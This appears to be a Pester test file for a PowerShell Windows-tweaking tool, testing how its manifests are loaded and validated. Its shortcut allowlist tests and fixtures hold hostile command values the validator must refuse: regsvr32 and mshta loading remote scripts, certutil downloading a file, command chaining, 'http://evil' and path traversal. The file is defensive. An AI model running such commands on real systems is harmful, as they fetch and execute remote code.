#Requires -Version 5.1
# Pester 5 - src/core/Manifest.ps1 (ARCHITECTURE 8, 13.5). Sample manifests live in TestDrive.

BeforeAll {
    . (Join-Path $PSScriptRoot '_CoreTestHelper.ps1')
    Register-TestSafetyMock

    function New-TestTweak {
        [CmdletBinding(SupportsShouldProcess)]
        param([string]$Id, [string]$Tipo = 'registry', [string]$Risco = 'baixo', [string]$Categoria = 'desempenho', [hashtable]$Extra = @{})
        if (-not $PSCmdlet.ShouldProcess($Id, 'sample')) { return }
        $t = [ordered]@{
            id = $Id; nome = "tweak.$Id.nome"; descricao = "tweak.$Id.desc"; oQueMuda = "tweak.$Id.muda"; comoDesfazer = "tweak.$Id.desfaz"
            categoria = $Categoria; tipo = $Tipo; risco = $Risco; reiniciar = $false; reversivel = $true
        }
        if ($Tipo -eq 'registry') { $t.registry = @(@{ path = 'HKCU:\Software\AkariTest'; name = $Id; type = 'DWord'; value = 1; padrao = @{ ausente = $true } }) }
        foreach ($k in $Extra.Keys) { $t[$k] = $Extra[$k] }
        return $t
    }

    function Initialize-TestManifest {
        Initialize-TestCore
        $script:Config = Get-AkariPath -Name Config
        $assets = Get-AkariPath -Name Assets
        foreach ($f in @('tweaks\a.ps1', 'tweaks\a.undo.ps1', 'tweaks\a.detect.ps1', 'tweaks\b.bat', 'tweaks\b.undo.bat', 'tweaks\c.reg', 'tweaks\c.undo.reg', 'scripts\s.ps1', 'nvidia\p.nip')) {
            Write-TestFile -Path (Join-Path $assets $f) -Text 'x'
        }
        Write-TestJson -Path (Join-Path (Get-AkariPath -Name I18n) 'pt-BR.manifest.json') -Object ([ordered]@{ 'tweak.r1.nome' = 'Registro 1'; 'tweak.r1.desc' = 'd'; 'tweak.r1.muda' = 'm'; 'tweak.r1.desfaz' = 'u' })
        Initialize-AkariI18n -Language pt-BR
        $opcoes = @(@{ id = 'google'; nome = 'tweak.dns.opcao.google' }, @{ id = 'cloudflare'; nome = 'tweak.dns.opcao.cloudflare' })
        $tweaks = @(
            (New-TestTweak -Id 'r1')
            (New-TestTweak -Id 'r2' -Risco 'alto' -Categoria 'rede')
            (New-TestTweak -Id 'r3' -Extra @{ experimental = $true })
            (New-TestTweak -Id 'r4' -Extra @{ avancado = $true; requisitos = @{ ramMinGB = 64 } })
            (New-TestTweak -Id 'p1' -Tipo 'ps1' -Extra @{ aplicar = 'tweaks/a.ps1'; desfazer = 'tweaks/a.undo.ps1'; detect = 'tweaks/a.detect.ps1'; opcoes = $opcoes; timeoutSeg = 60 })
            (New-TestTweak -Id 'b1' -Tipo 'bat' -Categoria 'limpeza' -Extra @{ aplicar = 'tweaks/b.bat'; desfazer = 'tweaks/b.undo.bat' })
            (New-TestTweak -Id 'f1' -Tipo 'regfile' -Extra @{ arquivo = 'tweaks/c.reg'; desfazer = 'tweaks/c.undo.reg' })
            (New-TestTweak -Id 's1' -Tipo 'service' -Categoria 'servicos' -Extra @{ servicos = @(@{ nome = 'Fax'; startup = 'Disabled'; padrao = 'Manual'; parar = $true }) })
            (New-TestTweak -Id 'r1')
            (New-TestTweak -Id 'Bad_Id')
            (New-TestTweak -Id 'x1' -Extra @{ categoria = 'nada' })
            (New-TestTweak -Id 'x2' -Tipo 'ps1' -Extra @{ aplicar = 'tweaks/a.ps1' })
            (New-TestTweak -Id 'x3' -Tipo 'ps1' -Extra @{ aplicar = 'tweaks/naoexiste.ps1'; desfazer = 'tweaks/a.undo.ps1' })
            (New-TestTweak -Id 'x4' -Tipo 'regfile' -Extra @{ arquivo = '../../fora.reg' })
            (New-TestTweak -Id 'x5' -Extra @{ registry = @(@{ path = 'HKCU:\Software\AkariTest'; name = 'v'; type = 'DWord'; value = 1 }) })
            (New-TestTweak -Id 'x6' -Extra @{ registry = @(@{ path = 'HKCU:\Software\AkariTest'; name = 'v'; type = 'DWord'; value = -1; padrao = @{ value = 0 } }) })
            (New-TestTweak -Id 'x7' -Tipo 'service' -Extra @{ servicos = @(@{ nome = 'Fax'; startup = 'Off'; padrao = 'Manual' }) })
            (New-TestTweak -Id 'x8' -Extra @{ aplicar = 'tweaks/a.ps1' })
            (New-TestTweak -Id 'x9' -Extra @{ requisitos = @{ cor = 'azul' } })
            (New-TestTweak -Id 'x11' -Tipo 'regfile' -Extra @{ arquivo = 'tweaks/c.reg'; detect = 'scripts/s.ps1' })
            [ordered]@{ id = 'x10' }
        )
        Write-TestJson -Path (Join-Path $script:Config 'tweaks.json') -Object @{ versao = 1; tweaks = $tweaks }
        Write-TestJson -Path (Join-Path $script:Config 'presets.json') -Object @{ versao = 1; presets = @(
                @{ id = 'seguro'; nome = 'preset.seguro.nome'; descricao = 'preset.seguro.descricao'; risco = 'baixo'; revisar = $false; itens = @('r1', 'r2', 'r3', 'r4', 'p1', 'nao-existe') }
                @{ id = 'gamer'; nome = 'preset.gamer.nome'; descricao = 'preset.gamer.descricao'; risco = 'medio'; revisar = $false; destaque = $true; itens = @('r1', 'b1', 's1') }
                @{ id = 'extremo'; nome = 'preset.extremo.nome'; descricao = 'preset.extremo.descricao'; risco = 'alto'; revisar = $true; itens = @('r1', 'r2', 'r3', 'r4', 'p1', 'f1') }
                @{ id = 'extremo'; nome = 'preset.extremo.nome'; descricao = 'd'; risco = 'alto'; revisar = $true; itens = @() }
            )
        }
        Write-TestJson -Path (Join-Path $script:Config 'apps.json') -Object @{ versao = 1; apps = @(
                @{ id = 'Mozilla.Firefox'; nome = 'Firefox'; categoria = 'navegadores'; fonte = 'winget' }
                @{ id = '9NBLGGH4NNS1'; nome = 'App Installer'; categoria = 'utilitarios'; fonte = 'msstore' }
                @{ id = 'exm'; nome = 'EXM'; categoria = 'ferramentas'; fonte = 'url'; site = 'https://example.org' }
                @{ id = 'tool'; nome = 'Tool'; categoria = 'ferramentas'; fonte = 'url'; url = 'https://example.org/t.zip'; sha256 = ('a' * 64) }
                @{ id = 'semhash'; nome = 'X'; categoria = 'ferramentas'; fonte = 'url'; url = 'https://example.org/t.zip' }
                @{ id = 'Mozilla.Firefox'; nome = 'Dup'; categoria = 'navegadores'; fonte = 'winget' }
                @{ id = 'abc'; nome = 'Store errado'; categoria = 'jogos'; fonte = 'msstore' }
                @{ id = 'y'; nome = 'Y'; categoria = 'outra'; fonte = 'winget' }
            )
        }
        Write-TestJson -Path (Join-Path $script:Config 'gpu.json') -Object @{ versao = 1
            nvidia = @{ perfis = @(@{ id = 'perfil-1'; nome = 'nip.perfil-1.nome'; descricao = 'nip.perfil-1.desc'; arquivo = 'nvidia/p.nip'; risco = 'baixo'; resumo = @('nip.perfil-1.chip.1') }, @{ id = 'perfil-2'; nome = 'n'; descricao = 'd'; arquivo = 'nvidia/falta.nip'; risco = 'baixo'; resumo = @() }) }
            amd = @{ tweaks = @('r1', 'fantasma'); guia = @(@{ id = 'g1'; secao = 'guia.secao.a'; titulo = 'guia.g1.titulo'; valor = 'guia.g1.valor'; porque = 'guia.g1.porque' }, @{ id = 'g2' }) }
        }
        Write-TestJson -Path (Join-Path $script:Config 'scripts.json') -Object @{ versao = 1; scripts = @(
                @{ id = 'sc1'; arquivo = 'scripts/s.ps1'; descricao = 'script.sc1.desc'; risco = 'baixo'; reiniciar = $false; reversivel = $false; secao = 'manutencao'; argumentos = @('-Acao', 'Limpar'); requisitos = @{ edicao = 'Pro' } }
                @{ id = 'sc2'; arquivo = 'scripts/falta.ps1'; descricao = 'd'; risco = 'baixo'; reiniciar = $false; reversivel = $false; secao = 'scripts' }
                @{ id = 'sc3'; arquivo = 'scripts/s.ps1'; descricao = 'd'; risco = 'baixo'; reiniciar = $false; reversivel = $false; secao = 'scripts'; argumentos = @('a b') }
            )
        }
        Write-TestJson -Path (Join-Path $script:Config 'atalhos.json') -Object @{ versao = 1; atalhos = @(
                @{ id = 'som'; nome = 'atalho.som.nome'; icone = 'E767'; tipo = 'uri'; alvo = 'ms-settings:sound' }
                @{ id = 'gp'; nome = 'atalho.gp.nome'; icone = 'E713'; tipo = 'comando'; alvo = 'gpedit.msc'; requisitos = @{ edicao = 'Pro' } }
                @{ id = 'mau'; nome = 'atalho.mau.nome'; icone = 'E713'; tipo = 'comando'; alvo = 'cmd.exe & calc' }
                @{ id = 'uri2'; nome = 'atalho.x.nome'; icone = 'E713'; tipo = 'uri'; alvo = 'http://evil' }
                @{ id = 'regsvr'; nome = 'atalho.x.nome'; icone = 'E713'; tipo = 'comando'; alvo = 'regsvr32.exe'; argumentos = '/s /n /u /i:http://x/y.sct scrobj.dll' }
                @{ id = 'mshta'; nome = 'atalho.x.nome'; icone = 'E713'; tipo = 'comando'; alvo = 'mshta.exe'; argumentos = 'http://x/y.hta' }
                @{ id = 'nl'; nome = 'atalho.x.nome'; icone = 'E713'; tipo = 'uri'; alvo = "ms-settings:sound`n" }
                @{ id = 'nl2'; nome = 'atalho.x.nome'; icone = "E713`n"; tipo = 'uri'; alvo = 'ms-settings:sound' }
            )
        }
        $check = {
            param([string]$Id, [hashtable]$Mais = @{})
            $h = @{ id = $Id; categoria = 'jogo'; titulo = 'diag.hags.titulo'; porQueImporta = 'diag.hags.porque'; comoResolver = 'diag.hags.resolver'; severidadeSeFalhar = 'conferir'; tweaks = @(); abrir = $null; guia = $null; custo = 'rapido'; requerAdmin = $false }
            foreach ($k in $Mais.Keys) { $h[$k] = $Mais[$k] }
            $h
        }
        Write-TestJson -Path (Join-Path $script:Config 'diagnostico.json') -Object @{ versao = 1; checagens = @(
                (& $check 'c1' @{ tweaks = @('r1'); abrir = @(@{ tipo = 'atalho'; alvo = 'som' }, @{ tipo = 'pagina'; alvo = 'Tweaks' }); guia = 'bios-xmp'; timeoutSeg = 9 })
                (& $check 'c2')
                (& $check 'c1')
                (& $check '../x')
                (& $check 'd1' @{ categoria = 'outra' })
                (& $check 'd2' @{ tweaks = @('nao-existe') })
                (& $check 'd3' @{ abrir = @(@{ tipo = 'atalho'; alvo = 'mau' }) })
                (& $check 'd4' @{ abrir = @(@{ tipo = 'url'; alvo = 'http://x' }) })
                (& $check 'd5' @{ guia = '..\..\x' })
                (& $check 'd6' @{ timeoutSeg = 9999 })
                (& $check 'd7' @{ requerAdmin = 'sim' })
                (& $check 'd8' @{ custo = 'lento' })
                (& $check 'd9' @{ severidadeSeFalhar = 'grave' })
            )
        }
    }
}

Describe 'Import-AkariManifest' {
    BeforeAll {
        Initialize-TestManifest
        $script:Sys = [pscustomobject]@{ RamGB = 15.6; EdicaoFamilia = 'Home'; GpuFabricantes = @('nvidia'); CpuHibrida = $false; Build = 19045; Notebook = $false }
        $script:M = Import-AkariManifest -SystemInfo $script:Sys
        $script:Lines = Get-TestLogLine
    }

    It 'keeps only the valid tweaks in manifest order' {
        @($script:M.Tweaks | ForEach-Object { $_.id }) | Should -Be @('r1', 'r2', 'r3', 'r4', 'p1', 'b1', 'f1', 's1')
    }

    It 'warns once per invalid item with file, id and reason' {
        foreach ($pair in @(@('r1', 'duplicate id'), @('Bad_Id', "invalid 'id'"), @('x1', "invalid 'categoria'"), @('x2', "reversivel requires 'desfazer'"),
                @('x3', 'file not found'), @('x4', "invalid 'arquivo'"), @('x5', 'padrao'), @('x6', "invalid 'registry[0].value'"), @('x7', 'servicos.startup'),
                @('x8', 'not allowed'), @('x9', 'unknown requirement'), @('x10', 'missing field'), @('x11', "invalid 'detect'"))) {
            $rx = 'AVISO tweaks\.json: item "' + [regex]::Escape($pair[0]) + '" ignorado \(.*' + [regex]::Escape($pair[1])
            @($script:Lines | Where-Object { $_ -match $rx }).Count | Should -Be 1 -Because $pair[0]
        }
        $script:M.Avisos.Count | Should -BeGreaterThan 12
    }

    It 'adds the calculated properties' {
        $r1 = Get-AkariTweak -Id 'r1'
        $r1.Prefixo | Should -Be 'reg'
        (Get-AkariTweak -Id 's1').Prefixo | Should -Be 'svc'
        (Get-AkariTweak -Id 'b1').Prefixo | Should -Be 'bat'
        (Get-AkariTweak -Id 'f1').Prefixo | Should -Be 'reg'
        (Get-AkariTweak -Id 'p1').Prefixo | Should -Be 'ps1'
        ($r1.Presets -join ',') | Should -Be 'seguro,gamer,extremo'
        $r1.Visivel | Should -BeTrue
        $r1.Ordem | Should -Be 0
        $r4 = Get-AkariTweak -Id 'r4'
        $r4.Visivel | Should -BeFalse
        $r4.Motivos[0] | Should -Match '64 GB'
        Get-AkariTweak -Id 'nada' | Should -BeNullOrEmpty
    }

    It 'sanitizes the presets (defense in depth)' {
        $seguro = @($script:M.Presets | Where-Object { $_.id -eq 'seguro' })[0]
        ($seguro.itens -join ',') | Should -Be 'r1'
        $extremo = @($script:M.Presets | Where-Object { $_.id -eq 'extremo' })
        $extremo.Count | Should -Be 1
        ($extremo[0].itens -join ',') | Should -Be 'r1,r2,r3,r4,f1'
        ($extremo[0].ItensVisiveis -join ',') | Should -Be 'r1,r2,r3,f1'
        $extremo[0].RequerReinicio | Should -BeFalse
        foreach ($why in @('risco alto', 'experimental', 'avancado', 'item with opcoes', 'unknown tweak')) {
            @($script:Lines | Where-Object { $_ -match "presets\.json: item `"seguro:.*\($why\)" }).Count | Should -BeGreaterThan 0 -Because $why
        }
        @(Get-AkariPresetItem -PresetId extremo | ForEach-Object { $_.id }) | Should -Be @('r1', 'r2', 'r3', 'f1')
        @(Get-AkariPresetItem -PresetId gamer | ForEach-Object { $_.id }) | Should -Be @('r1', 'b1', 's1')
    }

    It 'lists only the categories with visible tweaks, in the schema order' {
        ($script:M.Categorias -join ',') | Should -Be 'desempenho,rede,servicos,limpeza'
    }

    It 'validates apps, gpu, scripts and shortcuts' {
        @($script:M.Apps | ForEach-Object { $_.id }) | Should -Be @('Mozilla.Firefox', '9NBLGGH4NNS1', 'exm', 'tool')
        @($script:M.Gpu.nvidia.perfis).Count | Should -Be 1
        ($script:M.Gpu.amd.tweaks -join ',') | Should -Be 'r1'
        @($script:M.Gpu.amd.guia).Count | Should -Be 1
        @($script:M.Scripts | ForEach-Object { $_.id }) | Should -Be @('sc1')
        $script:M.Scripts[0].Visivel | Should -BeFalse
        @($script:M.Atalhos | ForEach-Object { $_.id }) | Should -Be @('som', 'gp')
        @($script:M.Atalhos | Where-Object { $_.id -eq 'gp' })[0].Visivel | Should -BeFalse
    }

    It 'validates the checks: known links only, and an id that can be a file name' {
        @($script:M.Diagnostico | ForEach-Object { $_.id }) | Should -Be @('c1', 'c2')
        foreach ($pair in @(@('c1', "invalid 'id'"), @('../x', "invalid 'id'"), @('d1', "invalid 'categoria'"), @('d2', 'unknown tweak: nao-existe'), @('d3', 'unknown shortcut: mau'), @('d4', "invalid 'abrir'"),
                @('d5', "invalid 'guia'"), @('d6', "invalid 'timeoutSeg'"), @('d7', "invalid 'requerAdmin'"), @('d8', "invalid 'custo'"), @('d9', "invalid 'severidadeSeFalhar'"))) {
            $rx = 'AVISO diagnostico\.json: item "' + [regex]::Escape($pair[0]) + '" ignorado \(.*' + [regex]::Escape($pair[1])
            @($script:Lines | Where-Object { $_ -match $rx }).Count | Should -Be 1 -Because $pair[0]
        }
    }

    It 'logs the summary and the hidden count' {
        @($script:Lines | Where-Object { $_ -match 'INFO  Manifesto carregado: 8 tweaks, 4 apps, 1 perfil\(is\) \.nip, 1 scripts' }).Count | Should -Be 1
        @($script:Lines | Where-Object { $_ -match 'INFO  1 tweak oculto' }).Count | Should -Be 1
    }

    It 'warns about missing i18n keys but keeps the item' {
        @($script:Lines | Where-Object { $_ -match 'Texto sem tradu.*tweak\.r2\.nome' }).Count | Should -Be 1
        @($script:Lines | Where-Object { $_ -match 'tweak\.r1\.nome' }).Count | Should -Be 0
    }

    It 'shows everything without SystemInfo' {
        $m = Import-AkariManifest
        @($m.Tweaks | Where-Object { -not $_.Visivel }).Count | Should -Be 0
        (Get-AkariManifest).Carregado | Should -BeOfType [datetime]
    }
}

Describe 'Import-AkariManifest with broken or missing files' {
    BeforeEach { Initialize-TestCore }

    It 'returns an empty manifest with warnings when the files are missing' {
        $m = Import-AkariManifest
        $m.Tweaks.Count | Should -Be 0
        $m.Categorias.Count | Should -Be 0
        @($m.Avisos | Where-Object { $_ -match 'file not found' }).Count | Should -Be 7
    }

    It 'ignores files that are unreadable or have another versao' {
        $config = Get-AkariPath -Name Config
        Write-TestFile -Path (Join-Path $config 'tweaks.json') -Text '{ broken'
        Write-TestJson -Path (Join-Path $config 'apps.json') -Object @{ versao = 2; apps = @() }
        $m = Import-AkariManifest -ConfigRoot $config
        @($m.Avisos | Where-Object { $_ -match 'tweaks\.json' }).Count | Should -Be 1
        @($m.Avisos | Where-Object { $_ -match "apps\.json.*versao" }).Count | Should -Be 1
    }

    It 'imports quietly for workers and throws when never imported' {
        Remove-Variable -Name AkariManifestCache -Scope Script -ErrorAction SilentlyContinue
        { Get-AkariManifest } | Should -Throw '*not imported*'
        Get-AkariTweak -Id 'x' | Should -BeNullOrEmpty
        $before = @(Get-TestLogLine).Count
        $m = Get-AkariInternalManifest
        $m.Tweaks.Count | Should -Be 0
        @(Get-TestLogLine).Count | Should -Be $before
    }

    It 'logs and rethrows unexpected errors' {
        Mock Import-AkariInternalManifest { throw 'boom' }
        { Import-AkariManifest } | Should -Throw 'boom'
        @(Get-TestLogLine | Where-Object { $_ -match 'ERRO .*boom' }).Count | Should -Be 1
    }
}

Describe 'Test-AkariRequirement' {
    BeforeAll { Initialize-TestCore }

    It 'meets everything without requirements or without SystemInfo' {
        (Test-AkariRequirement -Requisitos $null -SystemInfo ([pscustomobject]@{ RamGB = 8 })).Atende | Should -BeTrue
        (Test-AkariRequirement -Requisitos @{ ramMinGB = 64 }).Atende | Should -BeTrue
    }

    It 'evaluates <Name>' -ForEach @(
        @{ Name = 'ram ok (tolerance)'; Req = @{ ramMinGB = 16 }; Sys = @{ RamGB = 15.6 }; Ok = $true; Rx = '' }
        @{ Name = 'ram low'; Req = @{ ramMinGB = 16 }; Sys = @{ RamGB = 15.4 }; Ok = $false; Rx = '16 GB' }
        @{ Name = 'edition'; Req = @{ edicao = 'Pro' }; Sys = @{ EdicaoFamilia = 'Home' }; Ok = $false; Rx = 'Pro' }
        @{ Name = 'edition ok'; Req = @{ edicao = 'Home' }; Sys = @{ EdicaoFamilia = 'Home' }; Ok = $true; Rx = '' }
        @{ Name = 'gpu list'; Req = @{ gpu = @('amd', 'intel') }; Sys = @{ GpuFabricantes = @('nvidia') }; Ok = $false; Rx = 'AMD ou Intel' }
        @{ Name = 'gpu via Gpus'; Req = @{ gpu = @('nvidia') }; Sys = @{ Gpus = @(@{ Fabricante = 'nvidia' }) }; Ok = $true; Rx = '' }
        @{ Name = 'hybrid yes'; Req = @{ cpuHibrida = $true }; Sys = @{ CpuHibrida = $false }; Ok = $false; Rx = 'P-cores' }
        @{ Name = 'hybrid no'; Req = @{ cpuHibrida = $false }; Sys = @{ CpuHibrida = $true }; Ok = $false; Rx = 'recomendado' }
        @{ Name = 'build'; Req = @{ buildMin = 22621 }; Sys = @{ Build = 19045 }; Ok = $false; Rx = '22621' }
        @{ Name = 'notebook yes'; Req = @{ notebook = $true }; Sys = @{ Notebook = $false }; Ok = $false; Rx = 'notebook' }
        @{ Name = 'notebook no'; Req = @{ notebook = $false }; Sys = @{ Notebook = $true }; Ok = $false; Rx = 'desktop' }
        @{ Name = 'unknown field'; Req = @{ buildMin = 22621 }; Sys = @{ RamGB = 8 }; Ok = $true; Rx = '' }
    ) {
        $r = Test-AkariRequirement -Requisitos ([pscustomobject]$Req) -SystemInfo ([pscustomobject]$Sys)
        $r.Atende | Should -Be $Ok
        if ($Rx) { $r.Motivos[0] | Should -Match $Rx } else { $r.Motivos.Count | Should -Be 0 }
    }
}

Describe 'Resolve-AkariAssetPath' {
    BeforeAll { Initialize-TestCore }

    It 'resolves inside assets/' {
        Resolve-AkariAssetPath -RelativePath 'tweaks/x.ps1' | Should -Be (Join-Path (Get-AkariPath -Name Assets) 'tweaks\x.ps1')
    }

    It 'refuses <Rel>' -ForEach @(@{ Rel = '../config/x.json' }, @{ Rel = 'tweaks/../../x.ps1' }, @{ Rel = 'C:\Windows\x.ps1' }, @{ Rel = '\\server\x.ps1' }, @{ Rel = 'C:x.ps1' }) {
        { Resolve-AkariAssetPath -RelativePath $Rel } | Should -Throw
    }
}

Describe 'Get-AkariAtalhoTargetError (allowlist of the shortcuts, 22.1.5)' {
    It 'accepts every shortcut of config/atalhos.json' {
        $json = ConvertFrom-Json ([System.IO.File]::ReadAllText((Join-Path $script:RepoRoot 'config\atalhos.json'), [System.Text.Encoding]::UTF8))
        @($json.atalhos).Count | Should -BeGreaterThan 20
        foreach ($a in $json.atalhos) {
            $argumentos = $null
            if ($a.PSObject.Properties['argumentos']) { $argumentos = $a.argumentos }
            Get-AkariAtalhoTargetError -Tipo $a.tipo -Alvo $a.alvo -Argumentos $argumentos | Should -Be '' -Because $a.id
        }
    }

    It 'refuses <Tipo> <Alvo> <Argumentos>' -ForEach @(
        @{ Tipo = 'comando'; Alvo = 'regsvr32.exe'; Argumentos = '/s /n /u /i:http://x/y.sct scrobj.dll' }
        @{ Tipo = 'comando'; Alvo = 'mshta.exe'; Argumentos = 'http://x/y.hta' }
        @{ Tipo = 'comando'; Alvo = 'cmd.exe'; Argumentos = '/c start calc' }
        @{ Tipo = 'comando'; Alvo = 'certutil.exe'; Argumentos = '-urlcache -split -f http://x/y' }
        @{ Tipo = 'comando'; Alvo = 'powershell.exe'; Argumentos = $null }
        @{ Tipo = 'comando'; Alvo = 'rundll32.exe'; Argumentos = 'shell32.dll,Control_RunDLL' }
        @{ Tipo = 'comando'; Alvo = 'wscript.exe'; Argumentos = $null }
        @{ Tipo = 'comando'; Alvo = 'cscript.exe'; Argumentos = $null }
        @{ Tipo = 'comando'; Alvo = 'control.exe'; Argumentos = $null }
        @{ Tipo = 'comando'; Alvo = 'control.exe'; Argumentos = 'powercfg.cpl /x' }
        @{ Tipo = 'comando'; Alvo = 'control.exe'; Argumentos = "powercfg.cpl`n" }
        @{ Tipo = 'comando'; Alvo = 'perfmon.exe'; Argumentos = '/report' }
        @{ Tipo = 'comando'; Alvo = 'perfmon.exe'; Argumentos = "/res`n" }
        @{ Tipo = 'comando'; Alvo = 'Taskmgr.exe'; Argumentos = '/x' }
        @{ Tipo = 'comando'; Alvo = 'devmgmt.msc'; Argumentos = '/s' }
        @{ Tipo = 'comando'; Alvo = "devmgmt.msc`n"; Argumentos = $null }
        @{ Tipo = 'comando'; Alvo = "rstrui.exe`n"; Argumentos = $null }
        @{ Tipo = 'comando'; Alvo = '..\rstrui.exe'; Argumentos = $null }
        @{ Tipo = 'comando'; Alvo = 'x.ps1'; Argumentos = $null }
        @{ Tipo = 'uri'; Alvo = "ms-settings:sound`n"; Argumentos = $null }
        @{ Tipo = 'uri'; Alvo = 'MS-SETTINGS:sound'; Argumentos = $null }
        @{ Tipo = 'uri'; Alvo = 'ms-settings:sound'; Argumentos = 'x' }
        @{ Tipo = 'uri'; Alvo = 'http://evil'; Argumentos = $null }
        @{ Tipo = 'URI'; Alvo = 'ms-settings:sound'; Argumentos = $null }
        @{ Tipo = 'url'; Alvo = 'x.exe'; Argumentos = $null }
    ) {
        Get-AkariAtalhoTargetError -Tipo $Tipo -Alvo $Alvo -Argumentos $Argumentos | Should -Not -BeNullOrEmpty
    }
}
